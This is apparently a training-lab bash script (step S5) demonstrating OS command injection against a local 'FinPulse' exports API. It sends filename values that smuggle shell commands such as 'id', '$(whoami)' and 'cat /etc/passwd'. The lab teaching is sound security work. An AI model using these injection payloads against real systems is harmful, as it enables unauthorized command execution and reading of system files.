#!/usr/bin/env bash
# S5 – OS command injection (SIMULATED shell – nothing is executed)
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -i -s -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"format":"csv","filename":"report"}'
show curl -i -s -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"format":"csv","filename":"report; id #"}'
show curl -s -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"format":"csv","filename":"report$(whoami)"}'
show curl -s -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"format":"csv","filename":"report | cat /etc/passwd #"}'
